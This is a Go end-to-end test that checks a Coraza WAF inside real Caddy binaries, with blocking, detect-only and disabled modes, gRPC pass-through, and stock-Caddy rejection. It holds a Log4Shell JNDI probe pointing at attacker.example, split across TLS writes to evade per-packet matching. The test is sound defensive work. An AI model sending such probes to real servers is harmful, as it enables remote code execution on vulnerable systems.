//go:build waf_real_caddy

// The ingress WAF against real Caddy binaries, over TLS (#4053, part of #662).
// Gated behind a build tag because it needs two of them:
//
//	WAF_CADDY_BIN    the release asset (`make build-caddy`), with coraza-caddy
//	STOCK_CADDY_BIN  a plain `xcaddy build` of the same Caddy version
//
// .github/workflows/waf-caddy-e2e.yml builds both and runs it. A missing binary
// fails the test rather than skipping it.

package app

import (
	"bufio"
	"bytes"
	"context"
	"crypto/tls"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"google.golang.org/grpc/codes"

	pb "github.com/footprintai/containarium/pkg/pb/containarium/v1"
)

const (
	wafWebHost = "web.waf.test"
	wafRPCHost = "rpc.waf.test"
)

// log4shell is a Log4Shell probe in a request header, cut inside the "${jndi"
// token so that no single write carries it: nothing that matches one packet's
// bytes can see it, and on the wire it is TLS besides.
func log4shell(host string) []string {
	return []string{
		"GET / HTTP/1.1\r\nHost: " + host + "\r\nUser-Agent: waf-e2e\r\nAccept: */*\r\nX-Api-Version: ${jn",
		"di:ldap://attacker.example/a}\r\nConnection: close\r\n\r\n",
	}
}

func plainRequest(host, method, contentType, body string) []string {
	head := method + " / HTTP/1.1\r\nHost: " + host + "\r\nUser-Agent: waf-e2e\r\nAccept: */*\r\nConnection: close\r\n"
	if contentType != "" {
		head += "Content-Type: " + contentType + "\r\nContent-Length: " + strconv.Itoa(len(body)) + "\r\n"
	}
	return []string{head + "\r\n" + body}
}

type syncBuffer struct {
	mu  sync.Mutex
	buf bytes.Buffer
}

func (b *syncBuffer) Write(p []byte) (int, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	return b.buf.Write(p)
}

func (b *syncBuffer) String() string {
	b.mu.Lock()
	defer b.mu.Unlock()
	return b.buf.String()
}

type realCaddy struct {
	adminURL string
	tlsAddr  string
	logs     *syncBuffer
}

func loopbackPort(t *testing.T) int {
	t.Helper()
	l, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("listen: %v", err)
	}
	defer l.Close()
	return l.Addr().(*net.TCPAddr).Port
}

// startRealCaddy runs the binary named by env with an empty TLS server, as the
// daemon's base config leaves it, and an internal issuer for the test hosts.
func startRealCaddy(t *testing.T, env string) *realCaddy {
	t.Helper()
	bin := os.Getenv(env)
	if bin == "" {
		t.Fatalf("%s is not set", env)
	}
	admin, port := loopbackPort(t), loopbackPort(t)
	cfg := fmt.Sprintf(`{
  "admin": {"listen": "127.0.0.1:%d"},
  "storage": {"module": "file_system", "root": %q},
  "apps": {
    "pki": {"certificate_authorities": {"local": {"install_trust": false}}},
    "http": {"servers": {"srv0": {
      "listen": ["127.0.0.1:%d"],
      "automatic_https": {"disable_redirects": true},
      "tls_connection_policies": [{}],
      "routes": []
    }}},
    "tls": {"automation": {"policies": [{"subjects": [%q, %q], "issuers": [{"module": "internal"}]}]}}
  }
}`, admin, t.TempDir(), port, wafWebHost, wafRPCHost)
	cfgPath := filepath.Join(t.TempDir(), "caddy.json")
	if err := os.WriteFile(cfgPath, []byte(cfg), 0o600); err != nil {
		t.Fatalf("write config: %v", err)
	}

	ctx, cancel := context.WithCancel(context.Background())
	logs := &syncBuffer{}
	cmd := exec.CommandContext(ctx, bin, "run", "--config", cfgPath)
	home := t.TempDir()
	cmd.Env = append(os.Environ(), "HOME="+home, "XDG_DATA_HOME="+home, "XDG_CONFIG_HOME="+home)
	cmd.Stdout, cmd.Stderr = logs, logs
	if err := cmd.Start(); err != nil {
		t.Fatalf("start caddy: %v", err)
	}
	t.Cleanup(func() {
		cancel()
		_ = cmd.Wait()
		if t.Failed() {
			t.Logf("caddy output:\n%s", logs.String())
		}
	})

	c := &realCaddy{
		adminURL: fmt.Sprintf("http://127.0.0.1:%d", admin),
		tlsAddr:  fmt.Sprintf("127.0.0.1:%d", port),
		logs:     logs,
	}
	for deadline := time.Now().Add(30 * time.Second); ; time.Sleep(100 * time.Millisecond) {
		resp, err := http.Get(c.adminURL + "/config/")
		if err == nil {
			resp.Body.Close()
			return c
		}
		if time.Now().After(deadline) {
			t.Fatalf("caddy admin API never came up: %v\n%s", err, logs.String())
		}
	}
}

// send writes each chunk as its own TLS record, with a pause between them, and
// returns the response status.
func (c *realCaddy) send(t *testing.T, host string, chunks []string) int {
	t.Helper()
	var conn *tls.Conn
	for deadline := time.Now().Add(30 * time.Second); ; time.Sleep(200 * time.Millisecond) {
		var err error
		// The certificate comes from this process's own throwaway CA.
		conn, err = tls.Dial("tcp", c.tlsAddr, &tls.Config{ServerName: host, InsecureSkipVerify: true}) //nolint:gosec
		if err == nil {
			break
		}
		if time.Now().After(deadline) {
			t.Fatalf("TLS to %s never succeeded: %v", host, err)
		}
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(20 * time.Second))

	for i, chunk := range chunks {
		if i > 0 {
			time.Sleep(200 * time.Millisecond)
		}
		if _, err := io.WriteString(conn, chunk); err != nil {
			t.Fatalf("write: %v", err)
		}
	}
	resp, err := http.ReadResponse(bufio.NewReader(conn), nil)
	if err != nil {
		t.Fatalf("read response: %v", err)
	}
	defer resp.Body.Close()
	return resp.StatusCode
}

func echoBackend(t *testing.T) (ip string, port int, hits *atomic.Int64) {
	t.Helper()
	hits = &atomic.Int64{}
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		hits.Add(1)
		if r.Header.Get("Upgrade") == "websocket" {
			w.Header().Set("Upgrade", "websocket")
			w.Header().Set("Connection", "Upgrade")
			w.WriteHeader(http.StatusSwitchingProtocols)
			return
		}
		w.Header().Set("Content-Type", "text/plain")
		_, _ = io.WriteString(w, "ok")
	}))
	t.Cleanup(srv.Close)
	addr := srv.Listener.Addr().(*net.TCPAddr)
	return addr.IP.String(), addr.Port, hits
}

// expect sends chunks and checks both the status and whether the request
// reached the backend.
func expect(t *testing.T, c *realCaddy, hits *atomic.Int64, step string, chunks []string, status int, reaches bool) {
	t.Helper()
	before := hits.Load()
	got := c.send(t, wafWebHost, chunks)
	reached := hits.Load() > before
	t.Logf("%s: status %d, reached backend %v", step, got, reached)
	if got != status || reached != reaches {
		t.Errorf("%s: status %d reached %v, want status %d reached %v", step, got, reached, status, reaches)
	}
}

func TestWAFRealCaddy(t *testing.T) {
	for _, chunk := range log4shell(wafWebHost) {
		if strings.Contains(chunk, "${jndi") {
			t.Fatalf("the probe is not split: %q", chunk)
		}
	}
	c := startRealCaddy(t, "WAF_CADDY_BIN")
	ip, port, hits := echoBackend(t)
	grpcIP, grpcPort := startGRPCServer(t)

	p := NewProxyManager(c.adminURL, "waf.test")
	if state, err := p.probeWAFModule(); err != nil || state != wafModulePresent {
		t.Fatalf("module probe = %v, %v; want present", state, err)
	}
	job := NewRouteSyncJob(nil, p, 0)
	want := []*RouteRecord{
		dbRoute(wafWebHost, ip, port, RouteProtocolHTTP),
		dbRoute(wafRPCHost, grpcIP, grpcPort, RouteProtocolGRPC),
	}
	syncAndCheck := func(step string) {
		t.Helper()
		if err := job.syncHTTPRoutes(want); err != nil {
			t.Fatalf("%s: sync: %v", step, err)
		}
		live, err := p.ListRoutes()
		if err != nil || len(live) != len(want) {
			t.Fatalf("%s: live routes = %+v, %v; want %d", step, live, err, len(want))
		}
		for _, r := range live {
			rec := want[0]
			if r.FullDomain == wafRPCHost {
				rec = want[1]
			}
			if job.needsUpdate(rec, r) {
				t.Errorf("%s: route %s still wants an update after the sync: %+v", step, r.FullDomain, r)
			}
		}
	}

	// Control: without the WAF the probe reaches the server.
	syncAndCheck("off")
	expect(t, c, hits, "control, WAF off", log4shell(wafWebHost), http.StatusOK, true)

	// Armed: the same bytes are blocked, on a route that already existed.
	p.WithWAF(DefaultWAFDirectives(true))
	syncAndCheck("block")
	expect(t, c, hits, "block, Log4Shell", log4shell(wafWebHost), http.StatusForbidden, false)
	expect(t, c, hits, "block, plain GET", plainRequest(wafWebHost, "GET", "", ""), http.StatusOK, true)

	// Without load_owasp_crs the "@" includes do not resolve and Caddy rejects
	// the config. The rejected replacement leaves the armed route serving.
	broken, _ := p.buildRoute(wafWebHost, ip, port, RouteProtocolHTTP)
	broken.Handle[0] = CaddyWAFHandler{Handler: "waf", Directives: DefaultWAFDirectives(true)}
	replaced, err := p.replaceRoute(broken, wafWebHost)
	if err == nil {
		raw, _ := json.Marshal(broken)
		t.Fatalf("caddy accepted a handler without load_owasp_crs (replaced=%v): %s", replaced, raw)
	}
	t.Logf("without load_owasp_crs: %v", err)
	expect(t, c, hits, "after a rejected update", log4shell(wafWebHost), http.StatusForbidden, false)

	// Ordinary REST traffic passes; the rules still apply.
	armedTraffic(t, c, hits)

	// The gRPC route has no handler: every kind of call works with blocking on.
	allOK := grpcResult{codes.OK, codes.OK, codes.OK}
	if got := realGRPC(t, c, "armed"); got != allOK {
		t.Errorf("armed, real gRPC = %+v, want all OK", got)
	}
	expect(t, c, hits, "armed, Log4Shell on the REST route beside it", log4shell(wafWebHost), http.StatusForbidden, false)
	// The cost, pinned: nothing sent to the gRPC route's host is inspected, an
	// ordinary HTTP/1.1 request included. The gRPC server itself answers it.
	got := c.send(t, wafRPCHost, log4shell(wafRPCHost))
	t.Logf("armed, Log4Shell as plain HTTP to the gRPC route: status %d (not inspected)", got)
	if got == http.StatusForbidden || got == http.StatusBadGateway {
		t.Errorf("armed, plain HTTP to the gRPC route: status %d, want the upstream's own answer", got)
	}
	listedRoutes := []*pb.ProxyRoute{
		{FullDomain: wafWebHost, Protocol: pb.RouteProtocol_ROUTE_PROTOCOL_HTTP, Active: true},
		{FullDomain: wafRPCHost, Protocol: pb.RouteProtocol_ROUTE_PROTOCOL_GRPC, Active: true},
	}
	p.AnnotateIngressWAF(listedRoutes)
	if listedRoutes[0].IngressWaf != pb.IngressWafStatus_INGRESS_WAF_STATUS_ATTACHED ||
		listedRoutes[1].IngressWaf != pb.IngressWafStatus_INGRESS_WAF_STATUS_UNPROTECTED_GRPC {
		t.Errorf("armed, listed WAF status = %s, %s", listedRoutes[0].IngressWaf, listedRoutes[1].IngressWaf)
	}

	// Detection only: passes, and the match is logged.
	p.WithWAF(DefaultWAFDirectives(false))
	syncAndCheck("detect")
	logged := strings.Count(c.logs.String(), "944150")
	expect(t, c, hits, "detect, Log4Shell", log4shell(wafWebHost), http.StatusOK, true)
	for deadline := time.Now().Add(10 * time.Second); strings.Count(c.logs.String(), "944150") <= logged; time.Sleep(100 * time.Millisecond) {
		if time.Now().After(deadline) {
			t.Error("detect: no log line for CRS rule 944150")
			break
		}
	}

	if got := realGRPC(t, c, "detect"); got != allOK {
		t.Errorf("detect, real gRPC = %+v, want all OK", got)
	}

	// Off again reaches the existing route too.
	p.wafEnabled, p.wafDirectives = false, ""
	syncAndCheck("disabled")
	expect(t, c, hits, "disabled again", log4shell(wafWebHost), http.StatusOK, true)
}

// A Caddy without the module: the route is served, unprotected, not rejected.
func TestWAFRealCaddy_StockCaddy(t *testing.T) {
	c := startRealCaddy(t, "STOCK_CADDY_BIN")
	ip, port, hits := echoBackend(t)

	p := NewProxyManager(c.adminURL, "waf.test")
	if state, err := p.probeWAFModule(); err != nil || state != wafModuleAbsent {
		t.Fatalf("module probe = %v, %v; want absent", state, err)
	}
	p.WithWAF(DefaultWAFDirectives(true))
	if err := p.AddRoute(wafWebHost, ip, port); err != nil {
		t.Fatalf("add route: %v", err)
	}
	expect(t, c, hits, "stock caddy, WAF requested", log4shell(wafWebHost), http.StatusOK, true)

	// What emitting the handler anyway would do: Caddy rejects it, and the
	// in-place replacement leaves the route alone.
	withWAF, _ := p.buildRoute(wafWebHost, ip, port, RouteProtocolHTTP)
	withWAF.Handle = PrependWAF(withWAF.Handle, true, DefaultWAFDirectives(true))
	if _, err := p.replaceRoute(withWAF, wafWebHost); err == nil {
		t.Fatal("stock caddy accepted a waf handler")
	} else {
		t.Logf("stock caddy rejects the handler: %v", err)
	}
	expect(t, c, hits, "after the rejected handler", plainRequest(wafWebHost, "GET", "", ""), http.StatusOK, true)
}
